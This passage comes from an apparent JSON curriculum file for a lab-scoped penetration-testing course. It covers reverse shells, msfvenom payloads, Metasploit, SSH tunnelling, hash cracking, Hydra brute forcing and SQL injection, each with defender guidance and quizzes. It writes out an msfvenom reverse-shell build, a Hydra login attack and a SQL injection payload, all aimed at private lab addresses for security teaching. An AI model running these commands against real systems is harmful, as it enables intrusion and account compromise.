          "practice": "Draw bind and reverse traffic flows, identify which side listens, prove the user identity after connection and explain why a callback does not prove privilege escalation.",
          "defender": "Look for shells spawned by unexpected services, unusual outbound connections, suspicious process ancestry and unexpected listeners. Restrict egress and alert on command interpreters launched by web/database services.",
          "quiz": {
            "question": "In a reverse shell, which system initiates the TCP connection?",
            "choices": [
              "The tester's listener",
              "The target initiates the callback to the tester",
              "The DNS server",
              "The router initiates it"
            ],
            "correct": 1,
            "explanation": "The target starts the outbound connection to a listener running on the tester."
          },
          "workedExample": "The reverse connection to 10.77.0.1:4444 establishes a shell channel. Run whoami/id inside the session to identify the actual account and privileges.",
          "troubleshooting": "Connection refused: listener is not active. Timeout: verify host-only route and VM firewall. Shell has no prompt: send a newline and verify the remote process; do not assume a TTY.",
          "cleanup": "Exit the session, stop Ncat with Ctrl+C and verify 4444 is no longer listening."
        },
        {
          "id": "payload-types",
          "title": "Payload generation, transfer and safe validation",
          "theory": "A payload is code or a command that performs an action on the target. A staged payload downloads or receives later stages; a stageless payload includes more functionality at once. Architecture, operating system, transport, listener configuration and endpoint controls must match.",
          "deepDive": "msfvenom generates payload artifacts and can encode/format them for a platform. The generated file is an executable program. A successful session proves code execution and a communication path only; it does not establish persistence, lateral movement or administrator rights.",
          "workflow": "Generate a harmlessly scoped reverse-shell payload for a disposable Linux guest on the private lab subnet, hash it, transfer it and execute it only after snapshotting the target.",
          "commands": [
            {
              "command": "msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.77.0.1 LPORT=4444 -f elf -o ./cq-lab.elf",
              "environment": "Kali host · normal user · assessment workspace",
              "purpose": "Build a Linux x64 reverse-shell executable that calls back to the host-only listener.",
              "options": [
                "-p selects a Linux x64 reverse TCP payload",
                "LHOST sets the callback to the host-only Kali IP",
                "LPORT sets TCP 4444",
                "-f elf selects Linux ELF output",
                "-o writes the artifact to the named path"
              ],
              "expected": "msfvenom prints payload size/format information and creates cq-lab.elf.",
              "boundary": "Only generate for the disposable CyberQuest target VM and the private 10.77.0.0/24 network. Never deploy on your host or a production system."
            },
            {
              "command": "sha256sum ./cq-lab.elf && file ./cq-lab.elf",
              "environment": "Kali host · normal user",
              "purpose": "Record the generated artifact hash and confirm its file type before transfer.",
              "options": [
                "sha256sum calculates SHA-256",
                "&& runs file only after hashing succeeds",
                "file identifies the executable format and architecture"
              ],
              "expected": "A SHA-256 digest and a Linux ELF executable classification.",
              "boundary": "Keep the payload inside the lab workspace and remove it after the exercise."
            }
          ],
          "practice": "Record payload type, architecture, callback address/port, hash, transfer method, target account, process tree and evidence of execution.",
          "defender": "Monitor process creation, executable files in writable directories, unexpected outbound callbacks, endpoint prevention events and child processes of services.",
          "quiz": {
            "question": "A successful reverse-shell session proves what by itself?",
            "choices": [
              "The host is fully compromised as administrator",
              "The payload executed and a connection was established",
              "Persistence is installed",
              "The network is safe"
            ],
            "correct": 1,
            "explanation": "Privilege, impact and persistence must be validated separately."
          },
          "workedExample": "A callback to 10.77.0.1:4444 followed by whoami showing the synthetic low-privilege user proves code execution as that account, not administrator access.",
          "troubleshooting": "No callback: check the listener, private route, target firewall and architecture. Payload blocked: preserve the endpoint alert rather than disabling security controls.",
          "cleanup": "Stop the session, remove cq-lab.elf from both disposable machines, revert the target snapshot and verify no payload process remains."
        }
      ],
      "assessment": {
        "question": "Which statement best describes staged vs stageless payloads?",
        "choices": [
          "They are different network cards",
          "Staged payloads receive later components; stageless payloads carry more functionality at once",
          "A reverse shell is always staged",
          "A payload proves administrator access"
        ],
        "correct": 1,
        "explanation": "The distinction describes how payload components are delivered and executed."
      },
      "deliverable": "Foothold-validation record with listener, payload hash, network direction, identity, privilege and cleanup proof."
    },
    {
      "id": "metasploit-framework",
      "path": "pentest",
      "title": "Using the Metasploit Framework",
      "level": "Intermediate",
      "duration": "5–8 h",
      "summary": "Learn the Metasploit console, module taxonomy, auxiliary scanners, module options, controlled exploit validation and post-session evidence.",
      "prerequisites": [
        "nmap-enumeration",
        "assessment-setup"
      ],
      "tools": [
        "msfconsole",
        "msfvenom",
        "Nmap",
        "Metasploit"
      ],
      "sections": [
        {
          "id": "msf-console-modules",
          "title": "Console, module types and option review",
          "theory": "Metasploit is a framework with auxiliary, exploit, payload, post and encoder modules. Auxiliary modules support scanning and service interaction; exploit modules attempt to trigger a vulnerability; payloads define actions after exploitation. A module's presence does not prove a target is vulnerable.",
          "deepDive": "`RHOSTS` identifies targets, `RPORT` selects the service port, `LHOST`/`LPORT` define a callback, and `TARGET` may choose an OS/architecture-specific target profile. The correct workflow is read module metadata, identify required options, review side effects and bind the module to the exact lab asset.",
          "workflow": "Start msfconsole, search for an auxiliary SSH version scanner, read its module information and list required options. Do not run an exploit module until the target and side effects have been reviewed.",
          "commands": [
            {
              "command": "msfconsole -q",
              "environment": "Kali host · normal user",
              "purpose": "Open the Metasploit console without the startup banner.",
              "options": [
                "msfconsole starts the framework",
                "-q suppresses the banner"
              ],
              "expected": "A `msf6 >` prompt; version prefix can vary.",
              "boundary": "Starting the console does not authorize scanning. Keep later target values pinned to the named lab."
            },
            {
              "command": "search type:auxiliary name:ssh_version",
              "environment": "Metasploit console",
              "purpose": "Find an auxiliary SSH version scanner.",
              "options": [
                "search queries module names/metadata",
                "type:auxiliary filters to auxiliary modules",
                "name:ssh_version narrows the search"
              ],
              "expected": "A result may include `auxiliary/scanner/ssh/ssh_version`; names vary by release.",
              "boundary": "Search is local to Metasploit and sends no network packets."
            }
          ],
          "practice": "Read `info auxiliary/scanner/ssh/ssh_version` and `show options`. Record required and optional fields, references, side effects and the exact scope before running.",
          "defender": "Detect scan bursts, repeated probes, exploit-module request patterns, unexpected child processes and callbacks. Use firewall segmentation and EDR telemetry.",
          "quiz": {
            "question": "What is the proper first step after selecting a Metasploit module?",
            "choices": [
              "Run it with defaults",
              "Read info/options and verify scope, target and side effects",
              "Set RHOSTS to a public address",
              "Disable logging"
            ],
            "correct": 1,
            "explanation": "Module metadata and target scope must be reviewed before execution."
          },
          "workedExample": "An auxiliary version scanner is a reconnaissance action; its banner is not proof that a vulnerability is exploitable.",
          "troubleshooting": "If a module name is missing, update package metadata through the official Kali package manager and review the installed module list rather than downloading untrusted code.",
          "cleanup": "Exit with `exit`; retain the approved console output and ensure no session remains."
        },
        {
          "id": "msf-controlled-scan",
          "title": "Controlled auxiliary scanning and session validation",
          "theory": "A controlled scanner helps confirm a service fingerprint. An exploit module is a separate and higher-impact step. A successful session should be validated for user identity, privilege and process context; do not assume a shell is administrator/root.",
          "deepDive": "Module options are stateful. Old values can remain from a previous module. Before every run, verify `show options`, `show advanced`, `show targets` where relevant, and use `unset` to clear stale values. Prefer a service check before any exploit attempt.",
          "workflow": "Use only the local loopback service for the initial scanner demonstration. Compare Metasploit's result with Nmap's result.",
          "commands": [
            {
              "command": "use auxiliary/scanner/ssh/ssh_version",
              "environment": "Metasploit console",
              "purpose": "Select the SSH version scanner.",
              "options": [
                "use loads the named auxiliary module",
                "the module name identifies the SSH version scanner"
              ],
              "expected": "The console prompt changes to the module context.",
              "boundary": "This step only selects a module."
            },
            {
              "command": "set RHOSTS 127.0.0.1; set RPORT 22; show options; run",
              "environment": "Metasploit console · Kali loopback only",
              "purpose": "Set the target to Kali loopback, inspect all options, then run the version check.",
              "options": [
                "RHOSTS sets target host/list",
                "RPORT 22 selects TCP SSH port 22",
                "show options displays the current configuration",
                "run executes the auxiliary scanner"
              ],
              "expected": "A result only if an SSH service is listening on 127.0.0.1:22; otherwise connection refused/closed.",
              "boundary": "The command is deliberately restricted to 127.0.0.1. For another target, use only its explicit lab IP after scope confirmation."
            }
          ],
          "practice": "Compare Metasploit and Nmap outputs, explain service detection confidence and record the exact command/module version.",
          "defender": "Correlate service probes with firewall logs and host service logs. Distinguish an authorized scheduled assessment from unexpected external reconnaissance.",
          "quiz": {
            "question": "Does a Metasploit scanner finding a banner prove a CVE?",
            "choices": [
              "Yes, always",
              "No; version evidence needs configuration and exploit-precondition validation",
              "Only if the module is named exploit",
              "A closed port proves the CVE"
            ],
            "correct": 1,
            "explanation": "A banner is a fingerprint and requires separate vulnerability validation."
          },
          "workedExample": "The loopback scan may show no SSH service. That is a valid result; do not widen the target range to find one.",
          "troubleshooting": "Clear module options, exit the console and verify no sessions or listeners were created."
        }
      ],
      "assessment": {
        "question": "What is the key difference between auxiliary and exploit modules?",
        "choices": [
          "Auxiliary modules generally perform support/scanning tasks; exploit modules attempt to trigger a vulnerability",
          "There is no difference",
          "Exploit modules only format files",
          "Auxiliary modules always gain root"
        ],
        "correct": 0,
        "explanation": "Module type determines purpose and expected impact."
      },
      "deliverable": "Metasploit module review and loopback-only service validation record."
    },
    {
      "id": "pivoting-tunneling",
      "path": "pentest",
      "title": "Pivoting, Tunnelling and Port Forwarding",
      "level": "Intermediate",
      "duration": "5–8 h",
      "summary": "Understand pivot topology, SSH local/remote/dynamic forwarding, SOCKS proxies and the evidence defenders use to identify internal access through a jump host.",
      "prerequisites": [
        "networking-foundations",
        "shells-payloads",
        "active-directory-testing"
      ],
      "tools": [
        "ssh",
        "ss",
        "ip",
        "proxychains4",
        "Wireshark"
      ],
      "sections": [
        {
          "id": "pivot-model",
          "title": "Pivot hosts, routing and trust boundaries",
          "theory": "A pivot is an already-authorized intermediary host with reachability to another network. A tunnel encapsulates one protocol in another. A tester uses a pivot to access a specific internal service that is not directly reachable from the assessment workstation.",
          "deepDive": "SSH local forwarding (`-L`) creates a local listener and connects from the remote SSH server to a destination. Remote forwarding (`-R`) exposes a remote listener that forwards back to a local destination. Dynamic forwarding (`-D`) creates a SOCKS proxy. Each can expose internal services if bound broadly.",
          "workflow": "Use the Office Network or Windows AD lab to draw Kali → jump VM → private service. Check route tables and existing listeners before any forwarding.",
          "commands": [
            {
              "command": "ip -br addr && ip route && ss -lnt",
              "environment": "Kali host · normal user",
              "purpose": "Record interfaces, routing and listening TCP sockets before tunnelling.",
              "options": [
                "ip -br addr prints concise interface addresses",
                "&& runs next only if previous succeeds",
                "ip route displays routes",
                "ss -lnt shows TCP listeners using numeric ports"
              ],
              "expected": "Local interface and route details plus current TCP listening sockets.",
              "boundary": "Read-only inventory. Redact addresses before sharing output."
            }
          ],
          "practice": "Draw the pivot topology with source, jump host, internal target, listener bind address, port and route owner. Identify which side resolves the internal hostname.",
          "defender": "Monitor SSH forwarding options, unexpected SOCKS listeners, long-lived SSH sessions and traffic that crosses segmentation boundaries.",
          "quiz": {
            "question": "With SSH local forwarding, where does the local listening port exist?",
            "choices": [
              "On the SSH client workstation",
              "Only on the destination server",
              "On every router",
              "Only in DNS"
            ],
            "correct": 0,
            "explanation": "The SSH client creates the local listening socket."
          },
          "workedExample": "Local forwarding keeps the internal service off the user's directly routed network, but only while the SSH process runs.",
          "troubleshooting": "Port collision: select a different local port. Connection failure: test from the jump host to the internal destination before changing client settings.",
          "cleanup": "Stop the SSH process and confirm the local listener disappears."
        },
        {
          "id": "ssh-forwarding",
          "title": "Create, inspect and remove an SSH tunnel",
          "theory": "SSH forwarding syntax is precise and can expose a private service through a local port. Always bind the local listener to 127.0.0.1 unless the lab specifically requires another client, and keep the session short-lived.",
          "deepDive": "`ssh -L [bind_address:]local_port:destination_host:destination_port user@jump_host` makes the SSH server-side host connect to the destination. `ssh -D` makes SSH act as a SOCKS proxy. `-N` avoids opening a remote shell; `-f` backgrounds the client and can make cleanup less visible, so avoid it during beginner exercises.",
          "workflow": "Use the private network lab's jump VM and a synthetic internal web service. Verify the destination is reachable from the jump host before opening the tunnel.",
          "commands": [
            {
              "command": "ssh -N -L 127.0.0.1:18080:<INTERNAL_LAB_IP>:8080 <LAB_USER>@<JUMP_VM_IP>",
              "environment": "Kali host → private jump VM",
              "purpose": "Forward a local port to the internal HTTP service through the jump host.",
              "options": [
                "ssh connects to the jump VM",
                "-N requests no remote command/shell",
                "-L creates a local forward",
                "127.0.0.1:18080 is the local-only listener",
                "INTERNAL_LAB_IP:8080 is the destination as seen by the jump VM",
                "LAB_USER/JUMP_VM_IP are lab-only values"
              ],
              "expected": "SSH remains connected; `ss -lnt` shows 127.0.0.1:18080 listening. Open http://127.0.0.1:18080/ locally to test.",
              "boundary": "Substitute only the exact private IPs from the CyberQuest range. Do not bind to 0.0.0.0 or forward home/work services."
            }
          ],
          "practice": "Record the jump host, destination, local bind address, session duration, authentication method and evidence of access.",
          "defender": "Restrict `AllowTcpForwarding` where not needed, audit SSH authentication and identify unusual local ports created by SSH processes.",
          "quiz": {
            "question": "Why bind a local forward to 127.0.0.1?",
            "choices": [
              "To make it available to all LAN hosts",
              "To restrict access to the local workstation",
              "To disable encryption",
              "To bypass all target firewall rules"
            ],
            "correct": 1,
            "explanation": "Loopback binding prevents other LAN clients using the forwarded port."
          },
          "workedExample": "An HTTP response through the tunnel proves the jump host can reach the target service and forwarding works; it does not prove access to other subnets.",
          "troubleshooting": "If the tunnel authenticates but the browser cannot connect, verify the destination service from the jump host and check local port use with ss.",
          "cleanup": "Close the SSH process with Ctrl+C and verify port 18080 is no longer listening."
        }
      ],
      "assessment": {
        "question": "What makes pivoting evidence defensible?",
        "choices": [
          "Only a working SOCKS proxy",
          "A documented path, in-scope jump host, exact destination, observed service and cleanup",
          "A scan of every private subnet",
          "A public proxy IP"
        ],
        "correct": 1,
        "explanation": "Pivot evidence must document scope, network path, activity and stop condition."
      },
      "deliverable": "SSH pivot exercise report with local/remote network diagram, tunnel parameters and evidence."
    },
    {
      "id": "password-attacks",
      "path": "pentest",
      "title": "Password Attacks: Hashes, Wordlists, Rules and Credential Reuse",
      "level": "Intermediate",
      "duration": "5–8 h",
      "summary": "Study online/offline password attack models, password hash formats, salting/KDFs, John the Ripper and Hashcat with synthetic Linux hashes and lab accounts.",
      "prerequisites": [
        "password-auditing",
        "linux-fundamentals"
      ],
      "tools": [
        "John the Ripper",
        "Hashcat",
        "openssl",
        "Hydra",
        "CeWL"
      ],
      "sections": [
        {
          "id": "password-attack-types",
          "title": "Credential attack models and hash storage",
          "theory": "A brute-force attack tries many candidates against one account. Password spraying tries a small number against many accounts. Credential stuffing reuses exposed pairs. Offline cracking compares candidate-derived hashes with a stolen/test hash and does not contact the original authentication service.",
          "deepDive": "Password storage should use a unique salt and a deliberately slow password KDF such as Argon2id, scrypt or bcrypt. Fast unsalted hashes such as raw MD5/SHA-1/SHA-256 are inappropriate for password storage. Account lockout, rate limits, MFA, breached-password checks and monitoring mitigate online abuse.",
          "workflow": "Create a synthetic hash fixture in a local practice folder, inspect its algorithm prefix and hash it before using an offline candidate list.",
          "commands": [
            {
              "command": "openssl passwd -6 -salt cqlab 'demo-only'",
              "environment": "Kali host · normal user · local fixture only",
              "purpose": "Create a SHA-512-crypt hash of the published synthetic lab string.",
              "options": [
                "openssl passwd generates a password hash",
                "-6 selects SHA-512-crypt",
                "-salt cqlab supplies a fixed demonstration salt",
                "demo-only is a public training marker, not a personal password"
              ],
              "expected": "A `$6$...` hash string is printed; exact characters vary by OpenSSL build.",
              "boundary": "Only hash the synthetic string shown. Never place real passwords in shell history or command lines."
            }
          ],
          "practice": "Compare an unsalted SHA-256 digest with a salted slow KDF. Explain why salt uniqueness, iteration cost and MFA matter.",
          "defender": "Monitor failed authentication patterns, credential reuse indicators, password reset events, MFA changes and privileged account use.",
          "quiz": {
            "question": "What does a salt primarily do in password storage?",
            "choices": [
              "Encrypt the database",
              "Ensure identical passwords produce different stored hashes and defeat precomputed tables",
              "Replace MFA",
              "Make a hash reversible"
            ],
            "correct": 1,
            "explanation": "A unique salt prevents identical password hashes and makes precomputed tables less reusable."
          },
          "workedExample": "A `$6$` prefix identifies the SHA-512-crypt format; it does not reveal the password or prove a strong policy.",
          "troubleshooting": "Check that the hash is a synthetically generated example and that the expected tool format is installed.",
          "cleanup": "Do not keep synthetic passwords in a reused wordlist. Remove the fixture after the lab."
        },
        {
          "id": "offline-hash-audit",
          "title": "John/Hashcat offline candidate auditing",
          "theory": "Offline cracking uses a captured hash file and a candidate list. Its result depends on format identification, salt, candidate coverage, rules, hardware and runtime. A negative result is not proof that a password is uncrackable.",
          "deepDive": "John the Ripper can identify supported formats and run a wordlist. Hashcat uses explicit mode IDs. Keep each audit bound to a lab-created hash; do not use real `/etc/shadow`, client dumps or leaked credential lists in beginner exercises.",
          "workflow": "Create a file containing the synthetic SHA-512-crypt fixture and a tiny local list with the same public demo marker, then run John on that one fixture.",
          "commands": [
            {
              "command": "printf '%s\\n' '<LAB_SHA512_CRYPT_HASH>' > ./synthetic-shadow.txt && chmod 600 ./synthetic-shadow.txt",
              "environment": "Kali practice directory · normal user",
              "purpose": "Store one synthetic hash line in a protected file.",
              "options": [
                "printf writes one line",
                "%s prints the supplied string",
                " > creates/overwrites the output file",
                "chmod 600 restricts read/write to the owner"
              ],
              "expected": "A file containing one `$6$` style synthetic hash and owner-only permissions.",
              "boundary": "Replace the placeholder only with the synthetic hash just created. Keep the file outside Git."
            },
            {
              "command": "john --format=sha512crypt --wordlist=./lab-candidates.txt ./synthetic-shadow.txt",
              "environment": "Kali host · normal user · offline",
              "purpose": "Test the tiny synthetic candidate list against the one lab hash.",
              "options": [
                "john starts John the Ripper",
                "--format=sha512crypt selects SHA-512-crypt",
                "--wordlist selects the candidate file",
                "the final argument identifies the synthetic hash file"
              ],
              "expected": "John may report a recovered demo marker if it appears in the list; otherwise no password found.",
              "boundary": "Offline local audit only. Do not use real password files or personal/organisational wordlists."
            }
          ],
          "practice": "Record hash format, salt, source, candidate-list hash/count, command, runtime, result and recovery limits.",
          "defender": "Use slow unique KDFs, unique salts, MFA and password screening. Treat password-audit artifacts as sensitive evidence.",
          "quiz": {
            "question": "What does 'no password found' mean?",
            "choices": [
              "The password is impossible to recover",
              "The selected candidates did not match the supplied hash in this run",
              "The hash is encrypted",
              "The user has MFA"
            ],
            "correct": 1,
            "explanation": "A negative result is bounded by the chosen list, rules, format and runtime."
          },
          "workedExample": "John's `No password hashes left to crack` may mean it found the test hash or has nothing valid to process; inspect `john --show` before reporting.",
          "troubleshooting": "If John reports no hashes loaded, check the hash prefix, line format and whether the placeholder was replaced with a complete synthetic hash.",
          "cleanup": "Remove the hash file and temporary wordlist when finished; do not store recovered credentials in reports."
        }
      ],
      "assessment": {
        "question": "Which is the correct interpretation of offline cracking?",
        "choices": [
          "It sends guesses to the user login page",
          "It tests candidates locally against a stored hash",
          "It automatically grants account access",
          "It bypasses MFA"
        ],
        "correct": 1,
        "explanation": "Offline testing is separate from online authentication attempts."
      },
      "deliverable": "Password attack comparison and synthetic hash-audit report."
    },
    {
      "id": "login-brute-forcing",
      "path": "pentest",
      "title": "Login Brute Forcing, Spraying and Credential-Stuffing Validation",
      "level": "Intermediate",
      "duration": "5–8 h",
      "summary": "Distinguish online authentication attacks and test lockout, rate limits, MFA and telemetry against one synthetic SSH account in an isolated lab.",
      "prerequisites": [
        "password-attacks",
        "service-enumeration"
      ],
      "tools": [
        "Hydra",
        "Medusa",
        "Ncrack",
        "Fail2ban",
        "OpenSSH"
      ],
      "sections": [
        {
          "id": "online-auth-attacks",
          "title": "Brute force, spraying and credential stuffing",
          "theory": "Brute force tests many candidate passwords against one account. Spraying tests a small number across many accounts to avoid per-account thresholds. Credential stuffing reuses previously exposed username/password pairs. These patterns differ in pace, account distribution and telemetry.",
          "deepDive": "Online testing contacts the authentication service and can lock accounts, trigger MFA fatigue, create noise or disrupt operations. A professional test defines one synthetic account, a tiny candidate set, rate, maximum attempts, time window and stop condition before running.",
          "workflow": "Create a temporary SSH account on a disposable Linux target. Confirm the configured lockout policy, preserve the auth log and place three synthetic guesses in a local file.",
          "commands": [
            {
              "command": "printf '%s\\n' 'wrong-one' 'wrong-two' 'training-only-password' > ./lab-candidates.txt && chmod 600 ./lab-candidates.txt",
              "environment": "Kali assessment directory · normal user",
              "purpose": "Create a three-entry synthetic candidate file.",
              "options": [
                "printf writes three separate lines",
                "%s prints each candidate",
                " > creates/overwrites the file",
                "chmod 600 restricts access to the owner"
              ],
              "expected": "A three-line candidate file with owner-only permissions.",
              "boundary": "Only use disposable training values. Never add real/shared credentials or leaked lists."
            }
          ],
          "practice": "Explain the differences between brute force, spraying and stuffing. Design a rate/attempt ceiling and name the exact authentication event logs to observe.",
          "defender": "Detect failed logon bursts, distributed low-and-slow attempts, unusual source IP/ASN, later successful logon and password/MFA reset activity.",
          "quiz": {
            "question": "Which method tries a small number of common passwords against many users?",
            "choices": [
              "Brute force against one account",
              "Password spraying",
              "Offline hash cracking",
              "Port scanning"
            ],
            "correct": 1,
            "explanation": "Spraying distributes a small set of guesses across multiple identities."
          },
          "workedExample": "A three-line file demonstrates input preparation only; it does not yet prove an authentication service is vulnerable.",
          "troubleshooting": "Stop immediately if the target locks the account or the auth log shows unrelated activity. Do not retry around a lockout.",
          "cleanup": "Delete the candidate file and remove the temporary synthetic account when the lab concludes."
        },
        {
          "id": "hydra-controlled-test",
          "title": "Bounded authentication validation with Hydra",
          "theory": "Hydra can automate service login attempts. It must be configured against a single synthetic account on a private test target with a small candidate list and a low concurrency. Online password tests are not interchangeable with offline hash auditing.",
          "deepDive": "`-l` selects one login, `-P` selects a password file, `-t 1` uses one task, `-W` adds a pause between connections and `-f` stops after the first valid credential. The exact module syntax may vary by Hydra version; use `hydra -h` before executing.",
          "workflow": "Review the local help, run a bounded test against a private SSH service, and inspect the target's authentication log after the test.",
          "commands": [
            {
              "command": "hydra -h | head -n 24",
              "environment": "Kali host · normal user",
              "purpose": "Inspect installed Hydra syntax without attempting authentication.",
              "options": [
                "hydra starts the tool",
                "-h requests help",
                "| pipes help output to head",
                "head -n 24 limits output to 24 lines"
              ],
              "expected": "Usage text and module examples; exact wording varies by release.",
              "boundary": "No authentication request is made."
            },
            {
              "command": "hydra -l training-user -P ./lab-candidates.txt -t 1 -W 3 -f ssh://127.0.0.1:2222",
              "environment": "Kali host → local disposable SSH service",
              "purpose": "Test one synthetic login against the SSH service bound to loopback port 2222.",
              "options": [
                "-l selects one username",
                "-P selects the small candidate file",
                "-t 1 uses one parallel task",
                "-W 3 waits three seconds between connections",
                "-f stops after first success",
                "ssh://127.0.0.1:2222 fixes the module, host and port"
              ],
              "expected": "Hydra reports valid/invalid attempts or that the service is unavailable. A successful test should match the seeded lab account only.",
              "boundary": "Loopback only. The lab SSH server must be configured and bound to 127.0.0.1:2222. Never change this to a public/home/school host."
            }
          ],
          "practice": "Submit the exact attempt count, delay, account lockout result, server log evidence, success/failure, and recommended account defence.",
          "defender": "Use per-account and per-source throttling, MFA, breached-password controls and alerts for failed-to-successful sequences.",
          "quiz": {
            "question": "Why use `-t 1`, `-W 3` and `-f` in this lab?",
            "choices": [
              "To maximise guesses per second",
              "To reduce concurrency, slow attempts and stop once a match occurs",
              "To bypass account lockout",
              "To attack every username"
            ],
            "correct": 1,
            "explanation": "The options bound test intensity and stop after the first match."
          },
          "workedExample": "A successful Hydra result shows the synthetic account accepted a candidate; correlate target-side logs and verify no unrelated login was affected.",
          "troubleshooting": "If the service is not listening, check the loopback port with ss. If the account is locked, stop and restore it using the lab guide; do not continue guessing.",
          "cleanup": "Stop Hydra, remove candidate files, reset the synthetic password and verify the SSH service returns to baseline."
        }
      ],
      "assessment": {
        "question": "What makes an online authentication test safe and useful?",
        "choices": [
          "A large leaked password list",
          "One lab account, a tiny candidate set, low rate, lockout awareness and logs",
          "Disable MFA on a real account",
          "Run against the whole subnet"
        ],
        "correct": 1,
        "explanation": "Bounded inputs and telemetry make the test reproducible and reduce disruption."
      },
      "deliverable": "Online authentication test report with rate, lockout, log evidence and remediation."
    },
    {
      "id": "sql-injection-fundamentals",
      "path": "pentest",
      "title": "SQL Injection Fundamentals",
      "level": "Intermediate",
      "duration": "5–7 h",
      "summary": "Understand SQL query structure, input concatenation, boolean payloads, error/time signals, database context and parameterized remediation with the local synthetic web app.",
      "prerequisites": [
        "web-requests-apis",
        "assessment-setup"
      ],
      "tools": [
        "Burp Suite",
        "curl",
        "SQLite",
        "OWASP ZAP",
        "SQLMap"
      ],
      "sections": [
        {
          "id": "sqli-query-model",
          "title": "How SQL injection changes query structure",
          "theory": "SQL injection happens when an application concatenates untrusted input into SQL text. An attacker changes the meaning of the query instead of supplying only a data value. The root cause is that SQL syntax and user input are not kept separate.",
          "deepDive": "Read the vulnerable `/lab/sql` handler and compare `/fixed/sql`. The lab contains only three fictional profiles in an in-memory database. The unsafe route performs one read-only SELECT; the fixed route binds parameters. Learn quote termination, boolean conditions, comments, UNION concepts, error-based behaviour and time-based inference without extracting real data.",
          "workflow": "Start the local web lab or the isolated Office Network range. Capture a normal request, add one benign boolean expression and compare it with the parameterized route.",
          "commands": [
            {
              "command": "curl -iG --data-urlencode \"q=alex\" http://127.0.0.1:8088/lab/sql",
              "environment": "Kali host → loopback web lab",
              "purpose": "Send a normal search term to the vulnerable SQL route.",
              "options": [
                "-i includes response headers",
                "-G sends data as URL query parameters",
                "--data-urlencode encodes the q value safely",
                "127.0.0.1:8088 is the local training app"
              ],
              "expected": "HTTP 200 with fictional profile rows matching alex.",
              "boundary": "Only use the CyberQuest local web lab and synthetic profiles."
            },
            {
              "command": "curl -iG --data-urlencode \"q=' OR '1'='1\" http://127.0.0.1:8088/lab/sql",
              "environment": "Kali host → loopback web lab",
              "purpose": "Test a boolean SQL expression against the intentionally vulnerable read-only search.",
              "options": [
                "-i includes status/headers",
                "-G uses the query string",
                "--data-urlencode encodes apostrophes and spaces",
                "q is the vulnerable search parameter"
              ],
              "expected": "The vulnerable route may return more fictional rows because the injected expression changes the SELECT condition. Exact body depends on SQLite parsing.",
              "boundary": "This route performs a read-only SELECT against an in-memory synthetic database. Do not reuse the payload on other sites or APIs."
            },
            {
              "command": "curl -iG --data-urlencode \"q=' OR '1'='1\" http://127.0.0.1:8088/fixed/sql",
              "environment": "Kali host → loopback web lab",
              "purpose": "Repeat the same input against the parameterized comparison route.",
              "options": [
                "-i includes status/headers",
                "-G uses a query string",
                "--data-urlencode safely encodes the value",
                "/fixed/sql binds the value as data rather than SQL syntax"
              ],
              "expected": "HTTP 200 but no broad match; the payload is treated as an ordinary search string.",
              "boundary": "Local training route only; compare responses rather than attempting data extraction."
            }
          ],
          "practice": "Submit the original and injected requests, response difference, source-code root cause, parameterized fix and a regression-test case.",
          "defender": "Correlate unusual quote/boolean payloads, SQL errors, query-volume spikes and unexpected database access. Parameterize statements and use least-privileged database accounts.",
          "quiz": {
            "question": "Why does parameter binding stop this form of SQL injection?",
            "choices": [
              "It blocks every special character",
              "It keeps SQL syntax separate from user-supplied values",
              "It encrypts the database",
              "It hides the endpoint"
            ],
            "correct": 1,
            "explanation": "The database receives the value as data, not executable SQL syntax."
          },
          "workedExample": "Expected result: vulnerable route returns more training rows while fixed route searches for the literal characters; verify this by comparing the row IDs.",
          "troubleshooting": "If both results are identical, confirm the vulnerable endpoint and query string are correct. Restart the app to reset its in-memory database.",
          "cleanup": "Keep evidence in a local note. Restart the app when the lesson is complete; no persistent data is changed."
        },
        {
          "id": "sqli-automation",
          "title": "SQLMap verification and evidence limits",
          "theory": "SQLMap automates parameter testing. It should be used after manual understanding and with conservative settings; it may produce false positives or excessive requests if intensity is increased blindly.",
          "deepDive": "`-u` supplies a URL, `-p` selects the parameter, `--batch` automates prompts, `--risk` and `--level` adjust test breadth/intensity, and `--technique` narrows payload families. Avoid database dump options for this lab: the minimum proof is the synthetic row behaviour already visible.",
          "workflow": "Use SQLMap against only the loopback route and one parameter. Review tool output alongside the source and the fixed route.",
          "commands": [
            {
              "command": "sqlmap -u \"http://127.0.0.1:8088/lab/sql?q=alex\" -p q --batch --risk=1 --level=1",
              "environment": "Kali host → loopback web lab",
              "purpose": "Run a conservative automated test of the one q parameter.",
              "options": [
                "-u supplies the local URL",
                "-p q selects only the q parameter",
                "--batch uses non-interactive defaults",
                "--risk=1 selects the lowest risk setting",
                "--level=1 uses the base test level"
              ],
              "expected": "SQLMap reports whether the q parameter appears injectable; output depends on current tool version and the local route.",
              "boundary": "Keep host 127.0.0.1 and the named `/lab/sql` route. Do not add dump flags or substitute public targets."
            }
          ],
          "practice": "Compare manual and automated evidence, request count, confidence and limitations. Explain why a detected injection is not permission to dump data.",
          "defender": "Review WAF/application/database telemetry and alert on automated parameter probing, error sequences and unusual query patterns.",
          "quiz": {
            "question": "What is the appropriate proof threshold in this synthetic lab?",
            "choices": [
              "Dump the entire database",
              "Show the bounded difference between vulnerable and fixed read-only behaviour",
              "Create a database administrator",
              "Attempt data deletion"
            ],
            "correct": 1,
            "explanation": "The lab's fictional rows provide enough proof; data dumping is unnecessary."
          },
          "workedExample": "An SQLMap 'parameter appears injectable' message is one signal; confirm it against the manual route and source-code implementation.",
          "troubleshooting": "If the app is not running, start it using the Web Security Lab README. If SQLMap sees no parameter, inspect the exact URL and `-p q` setting.",
          "cleanup": "Stop SQLMap and keep only the request/response and tool summary. Restart the local app to reset in-memory state."
        }
      ],
      "assessment": {
        "question": "What proves a web vulnerability?",
        "choices": [
          "A product version guess",
          "A reproducible request/response showing security impact in the assigned local app",
          "A scanner severity label alone",
          "An error message without context"
        ],
        "correct": 1,
        "explanation": "A finding needs a reproducible, scoped observation and a validated impact."
      },
      "deliverable": "SQL injection comparison report with manual request, SQLMap result, root cause, parameterized fix and retest."
    },
    {
      "id": "xss-attacks",
      "path": "pentest",
      "title": "Cross-Site Scripting (XSS): Reflected, Stored and DOM Contexts",
      "level": "Intermediate",
      "duration": "5–7 h",
      "summary": "Study reflected, stored and DOM-based XSS, context-sensitive output encoding, browser execution boundaries, CSP and defensive detection using the local sandboxed reflection lab.",
      "prerequisites": [
        "web-requests-apis",
        "web-vulnerability-classes"
      ],
      "tools": [
        "Burp Suite",
        "OWASP ZAP",
        "Browser DevTools",
        "curl",
        "Python"
